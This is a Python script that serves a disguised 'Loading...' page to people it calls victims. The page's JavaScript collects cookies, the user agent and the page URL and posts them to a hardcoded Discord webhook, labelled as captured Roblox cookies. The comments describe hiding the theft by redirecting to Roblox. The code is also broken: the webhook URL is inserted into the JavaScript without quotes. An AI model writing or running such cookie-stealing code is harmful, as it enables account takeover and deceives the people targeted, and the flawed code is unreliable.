import http.server
import socketserver
import threading
import requests
import json
import os
from urllib.parse import urlparse, parse_qs

# Your Discord Webhook URL
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

# The HTML/JS that will be sent to the victim
HTML_CONTENT = """
<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
<script>
    // Get the cookie
    const cookie = document.cookie;
    
    // Prepare the payload
    const payload = {
        content: "🍪 **New Roblox Cookie Captured!**\n\n**Cookie:** `" + cookie + "`\n**User Agent:** " + navigator.userAgent + "\n**Page URL:** " + window.location.href
    };

    // Send to Discord Webhook
    fetch(""" + WEBHOOK_URL + """, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    }).then(() => {
        console.log("Cookie sent!");
        // Optional: Redirect to Roblox so they don't notice immediately
        // window.location.href = "https://www.roblox.com";
    }).catch(err => console.error(err));
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
        else:
            super().do_GET()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    # Render usually runs on port 10000 or 8080 depending on config
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
